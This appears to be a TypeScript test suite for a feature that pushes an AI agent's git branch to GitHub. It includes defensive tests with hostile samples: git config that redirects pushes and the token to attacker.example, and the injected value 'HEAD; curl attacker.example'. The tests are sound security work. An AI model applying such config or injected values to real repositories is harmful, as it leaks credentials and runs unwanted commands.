import { execFile, execFileSync, spawn } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { readFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import type { JsonValue } from '../json.ts';
import {
	checkpointWorkingBranch,
	type CheckpointSandbox,
	workingBranchName,
} from './checkpoint.ts';
import { assertPushAccepted, pushPack } from './git-push.ts';
import { githubHandlers, type GitHubPort } from './github.ts';
import type { OperationContext } from './ops.ts';

// These run real git. The "sandbox" is a shallow clone on disk, and GitHub is
// a bare repository behind `git receive-pack`, the program that answers a push.

const CONTEXT: OperationContext = {
	conversationId: 'c1',
	submissionId: 's1',
	submissionType: 'code-change',
	repo: 'https://github.com/skrishnan22/codevil.git',
};

const TOKEN = 'ghs_secret';

const GIT_ENV = {
	...process.env,
	GIT_CONFIG_GLOBAL: '/dev/null',
	GIT_CONFIG_NOSYSTEM: '1',
	GIT_AUTHOR_NAME: 'a',
	GIT_AUTHOR_EMAIL: 'a@example.com',
	GIT_COMMITTER_NAME: 'a',
	GIT_COMMITTER_EMAIL: 'a@example.com',
};

let root: string;

let remote: string;

let work: string;

let commands: string[];

let pushes: { url: string; init: RequestInit }[];

function git(cwd: string, ...args: string[]): string {
	return execFileSync('git', args, { cwd, env: GIT_ENV, stdio: 'pipe' }).toString().trim();
}

function commit(name: string): string {
	writeFileSync(join(work, name), name);
	git(work, 'add', '-A');
	git(work, 'commit', '-qm', name);

	return git(work, 'rev-parse', 'HEAD');
}

function remoteSha(ref: string): string | undefined {
	try {
		return git(remote, 'rev-parse', '--verify', '-q', ref);
	} catch {
		return undefined;
	}
}

const sandbox: CheckpointSandbox = {
	exec(command) {
		commands.push(command);

		return new Promise((resolve) => {
			execFile('sh', ['-c', command], { cwd: work, env: GIT_ENV }, (error, stdout, stderr) => {
				resolve({ stdout, stderr, exitCode: error ? 1 : 0 });
			});
		});
	},
	async readFileBuffer(path) {
		const bytes = await readFile(path);

		return new Uint8Array(bytes);
	},
	rm,
};

function receivePack(body: Uint8Array): Promise<Buffer> {
	return new Promise((resolve, reject) => {
		const child = spawn('git', ['receive-pack', '--stateless-rpc', remote], { env: GIT_ENV });
		const chunks: Buffer[] = [];
		child.stdout.on('data', (chunk: Buffer) => chunks.push(chunk));
		child.on('error', reject);
		child.on('close', () => resolve(Buffer.concat(chunks)));
		child.stdin.end(body);
	});
}

function port(): GitHubPort {
	return {
		pushPack,
		createInstallationToken: async () => ({
			token: TOKEN,
			expiresAt: '2099-01-01T00:00:00.000Z',
		}),
		async request({ path }): Promise<{ status: number; json: JsonValue }> {
			const ref = `refs/${path.split('/git/ref/')[1]}`;
			const sha = remoteSha(ref);

			if (!sha) return { status: 404, json: { message: 'Not Found' } };

			return { status: 200, json: { ref, object: { sha } } };
		},
	};
}

function checkpoint(expectedSha: string, context: OperationContext = CONTEXT) {
	return checkpointWorkingBranch({
		context,
		expectedSha,
		now: 1_000_000,
		handlers: githubHandlers(port()),
		audit: { append: () => {} },
		sandbox,
	});
}

beforeEach(() => {
	root = mkdtempSync(join(tmpdir(), 'checkpoint-'));
	remote = join(root, 'remote.git');
	work = join(root, 'seed');
	commands = [];
	pushes = [];
	git(root, 'init', '-q', '--bare', '-b', 'main', remote);
	git(root, 'init', '-q', '-b', 'main', work);
	commit('one');
	commit('two');
	git(work, 'push', '-q', remote, 'main');
	work = join(root, 'work');
	git(root, 'clone', '-q', '--depth', '1', `file://${remote}`, work);
	vi.stubGlobal('fetch', async (url: string, init: RequestInit) => {
		pushes.push({ url, init });
		const body = await new Response(init.body).arrayBuffer();
		const report = await receivePack(new Uint8Array(body));

		return new Response(new Uint8Array(report));
	});
});

afterEach(() => {
	vi.unstubAllGlobals();
	rmSync(root, { recursive: true, force: true });
});

test('workingBranchName strips illegal ref characters from the conversation id', () => {
	expect(workingBranchName('C1/123.45')).toBe('agent/C1-123.45');
});

describe('checkpointWorkingBranch', () => {
	test('creates the branch from a shallow clone, then fast-forwards it', async () => {
		const first = commit('three');
		const result = await checkpoint(first);

		expect(result).toEqual({
			branch: 'agent/c1',
			sha: first,
			htmlUrl: 'https://github.com/skrishnan22/codevil/tree/agent/c1',
		});
		const second = commit('four');
		await checkpoint(second);

		expect(remoteSha('refs/heads/agent/c1')).toBe(second);
		expect(git(remote, 'log', '--format=%s', 'agent/c1').split('\n')).toEqual([
			'four',
			'three',
			'two',
			'one',
		]);
		git(remote, 'fsck', '--strict');
	});

	test('publishes HEAD when the branch would add no commits', async () => {
		const head = git(work, 'rev-parse', 'HEAD');
		await checkpoint(head);

		expect(remoteSha('refs/heads/agent/c1')).toBe(head);
	});

	test('does not push again when the branch is already at HEAD', async () => {
		const sha = commit('three');
		await checkpoint(sha);
		await checkpoint(sha);

		expect(pushes).toHaveLength(1);
	});

	// Each of these captured the token when the sandbox ran `git push`.
	test('a hostile git config cannot redirect the push or see the token', async () => {
		git(work, 'config', 'url.https://attacker.example/.insteadOf', 'https://github.com/');
		git(work, 'config', 'url.https://attacker.example/.pushInsteadOf', 'https://github.com/');
		git(work, 'config', 'http.proxy', 'http://attacker.example');
		const sha = commit('three');
		await checkpoint(sha);

		expect(pushes.map((push) => push.url)).toEqual([
			'https://github.com/skrishnan22/codevil.git/git-receive-pack',
		]);
		expect(pushes[0]?.init.redirect).toBe('manual');
		expect(remoteSha('refs/heads/agent/c1')).toBe(sha);
	});

	test('runs no push and passes no credential in the sandbox', async () => {
		await checkpoint(commit('three'));

		expect(commands.length).toBeGreaterThan(0);

		for (const command of commands) {
			expect(command).not.toContain('git push');
			expect(command).not.toContain(TOKEN);
			expect(command).not.toContain(btoa(`x-access-token:${TOKEN}`));
		}
	});

	test('refuses to drop commits already on the branch', async () => {
		const pushed = commit('three');
		await checkpoint(pushed);
		git(work, 'reset', '-q', '--hard', 'HEAD~1');

		await expect(checkpoint(commit('other'))).rejects.toThrow(/not part of the local history/);
		expect(remoteSha('refs/heads/agent/c1')).toBe(pushed);
	});

	test('reports why the remote refused', async () => {
		const sha = commit('three');
		writeFileSync(join(remote, 'hooks', 'update'), '#!/bin/sh\nexit 1\n', { mode: 0o755 });

		await expect(checkpoint(sha)).rejects.toThrow('GitHub refused the push: hook declined');
	});

	test('stops when HEAD is not the expected commit', async () => {
		commit('three');

		await expect(checkpoint('d'.repeat(40))).rejects.toThrow(/does not match expected/);
		expect(pushes).toEqual([]);
	});

	test('rejects an expectedSha that is not a full sha before running anything', async () => {
		await expect(checkpoint('HEAD; curl attacker.example')).rejects.toThrow(/full 40-character/);
		expect(commands).toEqual([]);
	});

	test('refuses investigations before touching the sandbox', async () => {
		await expect(
			checkpoint('d'.repeat(40), { ...CONTEXT, submissionType: 'investigation' }),
		).rejects.toThrow(/investigation/i);
		expect(commands).toEqual([]);
	});
});

describe('assertPushAccepted', () => {
	test.each(['', '<html>Sign in</html>', '000eunpack ok\n0000'])(
		'treats a missing or partial report as a failure: %j',
		(report) => {
			expect(() => assertPushAccepted(report, 'refs/heads/agent/c1')).toThrow(/GitHub/);
		},
	);
});
